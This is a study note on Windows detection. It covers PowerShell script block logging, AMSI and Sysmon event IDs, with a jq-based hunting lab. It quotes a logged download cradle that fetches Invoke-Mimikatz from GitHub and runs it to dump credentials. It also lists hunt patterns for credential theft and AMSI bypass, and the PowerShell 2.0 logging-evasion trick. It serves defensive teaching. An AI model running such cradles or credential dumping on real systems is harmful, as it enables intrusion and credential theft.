---
title: "PowerShell & Sysmon Logging"
parent: "[[S02 - Windows Endpoint & Server Security]]"
order: 3
status: sub-node
difficulty: medium
aliases:
  - "Script block logging"
  - "Event ID 4104"
  - "Sysmon"
  - "AMSI"
  - "Constrained Language Mode"
tags: [security, windows, powershell, sysmon, logs]
category: Security Roadmap
verified: 2026-12-18
---

# PowerShell & Sysmon Logging

**Parent:** [[S02 - Windows Endpoint & Server Security]] | **Track:** [[Security Roadmap]]

> [!info] Sub-Node
> PowerShell is on every Windows machine, can download and run code in memory, and talks to every part of the system, so attackers use it constantly. Logged properly, it also records exactly what they ran, after any obfuscation is undone. Sysmon adds what the built-in logs lack: process trees with hashes, network connections, DNS queries and access to LSASS. Together they are the backbone of Windows detection.

> [!abstract] What you will be able to do after this note
> - Turn on script block, module and transcription logging, and know what each records
> - Hunt real 4104 events for download cradles, encoded commands and credential theft tools
> - Explain why keyword hunting is noisy, and how to make it less so
> - Explain AMSI, Constrained Language Mode, and why PowerShell 2.0 must be gone
> - Name the Sysmon event IDs a SOC uses most, and choose a starting configuration

> [!tip] Certification mapping
> | Exam | Where this note fits |
> | :--- | :--- |
> | **CompTIA Security+ (SY0-701)** | 2.4 Indicators of malicious activity; 4.4 Monitoring; 4.9 Data sources |
> | **CompTIA CySA+ (CS0-003)** | Endpoint log analysis, malicious scripts |

---

## 1. Why PowerShell, and What to Log

> [!model] Mental model: log what PowerShell actually ran, not what was typed
> Attackers encode and obfuscate commands so they look like noise on the command line. But PowerShell has to turn them back into real code before running them, and **script block logging** records that real code. Turn it on and most obfuscation stops hiding anything.

| Logging | Event | Records | Turn on |
| :--- | :--- | :--- | :--- |
| **Script block logging** | 4104 in PowerShell/Operational | The code of every script block, after decoding | Group Policy: Windows Components, Windows PowerShell, Turn on PowerShell Script Block Logging |
| **Module logging** | 4103 | Commands run and their parameters | Same place, Turn on Module Logging (modules: `*`) |
| **Transcription** | text files | Everything typed and printed, per session | Same place, Turn on PowerShell Transcription, to a protected share |

Even with script block logging off, PowerShell 5 and later log blocks it considers suspicious as **warnings** in 4104. Turn it on fully anyway.

Related protections:

- **AMSI** (Antimalware Scan Interface): PowerShell, VBScript, JScript and Office macros pass decoded code to the antivirus before running it. Attackers try to disable AMSI in memory, which itself shows up in 4104 and EDR.
- **Constrained Language Mode**: when App Control for Business (fourth note) enforces a policy, PowerShell for normal users can only use safe language features, which breaks most attack scripts.
- **PowerShell 2.0** had none of this logging and AMSI. Microsoft removed it from current Windows 11 and Server 2025 builds; on older systems, remove the optional feature, or attackers run `powershell -version 2` to avoid logging.

---

## 2. Lab: Hunting Script Blocks

Use the samples and converter from [[Windows Security Event Logs]]. The file `Powershell-Invoke-Obfuscation-many.jsonl` holds 302 script blocks recorded while someone downloaded and ran an obfuscation framework and a credential theft script.

A hunt script that counts **script blocks** (not lines) matching each pattern:

```bash
# ps-hunt.sh FILE.jsonl: how many PowerShell script blocks (event 4104) match each pattern
for p in 'DownloadString|DownloadFile|Invoke-WebRequest' '\bIEX\b|Invoke-Expression' \
         'FromBase64String' 'Invoke-Mimikatz|sekurlsa'; do
  n=$(jq -s --arg p "$p" '[.[] | select(.id==4104) | select(.ScriptBlockText | test($p; "i"))] | length' "$1")
  printf '%4d  %s\n' "$n" "$p"
done
```

```bash
bash ps-hunt.sh Powershell-Invoke-Obfuscation-many.jsonl
```

Then look at the matches for the most serious pattern:

```bash
jq -r 'select(.id==4104) | select(.ScriptBlockText | test("Invoke-Mimikatz"; "i"))
       | "\(.time) \(.ScriptBlockText[0:200])"' Powershell-Invoke-Obfuscation-many.jsonl | head -2
```

> [!warning] Keywords are noisy
> A first version of this hunt matched `IEX` without word boundaries and counted every line mentioning `iexplore.exe`. The file also contains the source code of the obfuscation tool itself, full of the words you search for. Use word boundaries (`\b`), count script blocks rather than lines, and check the `Path` field: a block from a known admin script in a known path is different from a one-line block typed interactively.

**Process creation without PowerShell.** Attack frameworks also compile C# on the fly. Look at what a PowerShell attack tool started:

```bash
jq -r 'select(.id==4688) | "\(.time[11:19]) \(.NewProcessName)"' psattack-security.jsonl | sed -n '5,8p'
```

**Practice:**

- [ ] Run the hunt and the Mimikatz query; write which ATT&CK techniques the download cradle maps to (look them up with `attack.sh` from [[Attack Lifecycle & MITRE ATT&CK]])
- [ ] Add a pattern for AMSI bypass attempts (`AmsiUtils|amsiInitFailed`) to the hunt and run it
- [ ] On your Windows VM, enable script block logging, run `Get-Process | Select-Object -First 1`, and find the 4104 event in Event Viewer

---

## 3. Sysmon

**Sysmon** (System Monitor, from Microsoft Sysinternals) is a free driver and service that writes detailed events to `Microsoft-Windows-Sysmon/Operational`. Most SOCs deploy it on servers and many on workstations; Windows 11 and Windows Server 2025 also have a built-in Sysmon as an optional feature (Settings, Optional features, or `Dism /Online /Enable-Feature /FeatureName:Sysmon`). It writes to the same log with the same event IDs, still needs a configuration, and cannot run alongside the standalone Sysinternals Sysmon, which must be uninstalled first.

| Sysmon ID | Records | Why analysts care |
| :--- | :--- | :--- |
| **1** | Process creation, with full command line, hashes, **parent process** and user | Process trees: Word starting PowerShell is an attack |
| **3** | Network connection by a process | Which program talked to which IP and port |
| **7** | Image (DLL) loaded | DLL side-loading |
| **8** | CreateRemoteThread | Code injection into another process |
| **10** | Process access | Something opening **LSASS** memory |
| **11** | File created | Dropped payloads |
| **12/13/14** | Registry key and value changes | Run keys and other persistence |
| **22** | DNS query, with the process that made it | Malware domains |
| **23/26** | File deleted (archived / logged) | Cleanup by attackers |
| **25** | Process tampering | Process hollowing |

Sysmon logs nothing useful without a **configuration** that says what to include and exclude. Start from a maintained community config such as SwiftOnSecurity's `sysmon-config` or Olaf Hartong's `sysmon-modular`, then tune it to your noise:

```powershell
sysmon64.exe -accepteula -i sysmonconfig.xml   # install with a config
sysmon64.exe -c sysmonconfig.xml               # update the config
```

An EDR product (fourth note) records similar data in its own format; with an EDR in place, some teams use Sysmon only where the EDR has gaps.

---

## 4. What You Will Stumble Upon at Work

- **Admin scripts that look malicious**: inventory and deployment scripts use `Invoke-WebRequest` and Base64 too. Build an allow-list of known script paths and signers.
- **Huge 4104 volumes**: big modules produce thousands of blocks on import. Filter by `MessageNumber`/`MessageTotal` and `Path`.
- **`-EncodedCommand` on the command line**: decode it (`base64 -d | iconv -f UTF-16LE`) before judging.
- **Parent-child pairs**: `winword.exe` → `powershell.exe`, `w3wp.exe` → `cmd.exe`, `services.exe` → random name. Sysmon event 1 shows the parent.
- **Sysmon not installed or untuned**: a common finding in assessments.

---

## Read the Output

Real output from the lab above. Work out what it means, then open the explanation. These also appear in Flashcards under *Read the output*.

> [!output] What did this script block do?
> ```text
> 2017-08-30T16:31:57.3828271Z IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/mattifestation/PowerSploit/master/Exfiltration/Invoke-Mimikatz.ps1'); Invoke-Mimikatz -DumpCreds
> ```
> A classic download cradle: download a script as text and run it in memory with `IEX` (Invoke-Expression), so nothing is written to disk. The script is a PowerShell port of Mimikatz, and `-DumpCreds` reads credentials from LSASS. This one line is execution, credential access and command-and-control at once, and script block logging captured it in full.

> [!output] Hunt results. Which line would you look at first, and why is the second one so high?
> ```text
>    7  DownloadString|DownloadFile|Invoke-WebRequest
>   49  \bIEX\b|Invoke-Expression
>   24  FromBase64String
>    6  Invoke-Mimikatz|sekurlsa
> ```
> Start with the six Mimikatz blocks: credential theft is a confirmed compromise. `IEX` is high because the file also contains the obfuscation tool's own source code, which uses it constantly. Counts tell you where to look, not what happened; read the blocks.

> [!output] A PowerShell attack tool started these. What is the compiler doing here?
> ```text
> 18:27:43 C:\Users\IEUser\Desktop\PSAttack\x86\PSAttack.exe
> 18:27:43 C:\Windows\System32\conhost.exe
> 18:27:44 C:\Windows\Microsoft.NET\Framework\v4.0.30319\csc.exe
> 18:27:45 C:\Windows\Microsoft.NET\Framework\v4.0.30319\cvtres.exe
> ```
> An attack tool run from a user's desktop immediately starts the C# compiler (`csc.exe`) to build code on the fly, a way to run attack code without `powershell.exe` itself. Compilers started by unusual programs, and executables running from user folders, are both worth alerting on.

---

## Self-Check Questions

> [!question]- 1. Why is script block logging effective against obfuscation?
> It records the code PowerShell actually runs, after decoding and deobfuscation.

> [!question]- 2. Which event ID is a PowerShell script block, and in which log?
> 4104, in Microsoft-Windows-PowerShell/Operational.

> [!question]- 3. What is a download cradle?
> A command that downloads code and runs it in memory, such as `IEX (New-Object Net.WebClient).DownloadString(...)`.

> [!question]- 4. Why must PowerShell 2.0 be removed?
> It has no script block logging and no AMSI, so attackers use `-version 2` to avoid both.

> [!question]- 5. What does AMSI do?
> Passes decoded script content from PowerShell, script hosts and Office macros to the antivirus for scanning before it runs.

> [!question]- 6. What does Constrained Language Mode do, and when does it apply?
> It limits PowerShell to safe language features; it is enforced for users when an application control policy is active.

> [!question]- 7. Which Sysmon events show process creation, network connections and DNS queries?
> 1, 3 and 22.

> [!question]- 8. Which Sysmon event can show credential theft from LSASS?
> 10, process access, when a process opens LSASS memory.

> [!question]- 9. Why does Sysmon need a configuration file?
> Without one it records little of value; the config selects what to include and filters noise.

> [!question]- 10. How do you make keyword hunting in 4104 less noisy?
> Use word boundaries, count script blocks not lines, and check the script's path and signer against known admin scripts.

---

## Quick Cheat Sheet

| Goal | How |
| :--- | :--- |
| Script blocks on Linux | `jq -r 'select(.id==4104) \| .ScriptBlockText' FILE.jsonl` |
| On Windows | `Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-PowerShell/Operational'; Id=4104}` |
| Decode `-EncodedCommand` | `echo BASE64 \| base64 -d \| iconv -f UTF-16LE` |
| Remove PowerShell 2.0 (older Windows) | `Disable-WindowsOptionalFeature -Online -FeatureName MicrosoftWindowsPowerShellV2Root` |
| Install Sysmon | `sysmon64.exe -accepteula -i sysmonconfig.xml` |
| Sysmon IDs | 1 process, 3 network, 10 process access, 11 file, 13 registry, 22 DNS |
| Red flags | download cradles, `-enc`, AMSI bypass strings, Office or web servers starting shells |

---

## Connections

- **Parent:** [[S02 - Windows Endpoint & Server Security]]
- **Related:** [[Windows Security Event Logs]], [[Attack Lifecycle & MITRE ATT&CK]], [[S07 - Endpoint Detection & Threat Hunting]]
